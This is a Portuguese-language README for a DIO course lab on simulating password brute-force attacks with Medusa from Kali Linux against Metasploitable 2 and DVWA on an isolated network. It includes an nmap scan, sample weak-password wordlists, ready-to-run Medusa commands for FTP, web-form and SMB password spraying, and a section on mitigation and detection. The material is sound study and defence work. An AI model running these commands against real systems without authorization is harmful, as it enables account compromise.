# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto de estudo para o laboratório da DIO. A ideia aqui é explicar, de forma simples e organizada, como funcionam testes de senha em rede isolada, o que a ferramenta faz na prática, onde ela trava e como se defender.

> **Aviso legal:** Conteúdo apenas para estudo e defesa em laboratório isolado. Nunca teste isso em sistemas sem permissão.

## Ambiente de referência
- **Máquina de teste:** Kali Linux (`192.168.56.10` — exemplo em rede *host-only*)
- **Alvo de laboratório:** Metasploitable 2 / DVWA (`192.168.56.20` — exemplo em rede *host-only*)
- **Observação:** Esta entrega foca na documentação do desafio (sem necessidade de rodar ataque ao vivo nem enviar prints).

## Reconhecimento inicial
Antes de testar qualquer login, descobre-se quais portas e serviços estão abertos:

```bash
nmap -sV 192.168.56.20
```

## Wordlists (listas usadas como exemplo)
Os arquivos `wordlists/usuarios.txt` e `wordlists/senhas.txt` guardam nomes e senhas comuns para simulação:

- **Usuários (`wordlists/usuarios.txt`):** `admin`, `user`, `msfadmin`, `postgres`, `service`, `guest`, `root`
- **Senhas (`wordlists/senhas.txt`):** `admin`, `123456`, `password`, `msfadmin`, `postgres`, `service`, `senha123`, `toor`

## Cenários de simulação e validação (o que cada teste faz)
Você não precisa ter executado esses comandos numa máquina real para entender o fluxo — eles são só exemplos de referência do curso:

1. **FTP (porta 21) — testar várias combinações em sequência**
   Tenta pares de usuário e senha de uma lista num servidor de arquivos antigo.
   ```bash
   medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
   ```
   Confirmação manual de acesso: `ftp 192.168.56.20`

2. **Formulário web (DVWA) — testar tela de login**
   Simula envios automáticos num formulário HTML (`/dvwa/login.php`), informando onde entram usuário (`^USER^`), senha (`^PASS^`) e qual mensagem indica falha (`"Login failed"`).
   ```bash
   medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form \
     -m FORM:"/dvwa/login.php" \
     -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
     -m DENY-SIGNAL:"Login failed"
   ```

3. **SMB (porta 445) + `smbclient` — *password spraying* e checagem**
   Em vez de insistir várias vezes na mesma conta (o que bloqueia rápido), testa **uma senha comum** em vários usuários e depois confere os compartilhamentos visíveis.
   ```bash
   medusa -h 192.168.56.20 -U wordlists/usuarios.txt -p "senha123" -M smbnt -t 4
   smbclient -L //192.168.56.20 -U <usuario_valido>
   ```

## Limitações do Medusa
- **Bloqueio de conta:** várias falhas seguidas travam o usuário.
- **Defesas web:** tokens CSRF, CAPTCHA, WAF e limite de requisições atrapalham automações simples.
- **Barulho nos logs:** muitas conexões simultâneas chamam atenção de firewall, IDS/IPS e SIEM.
- **Autenticação moderna:** não resolve sozinho cenários com MFA, SSO ou OAuth.

## Como mitigar e detectar
- **MFA (autenticação em dois fatores):** mesmo se a senha vazar, o login não fecha fácil.
- **Senhas fortes e bloqueio/backoff:** evitar senhas óbvias e limitar tentativas (ex.: Fail2ban).
- **Menos exposição:** desligar serviços antigos desnecessários e segmentar a rede.
- **Monitoramento:** acompanhar picos de falhas de login e tentativas espalhadas por várias contas.
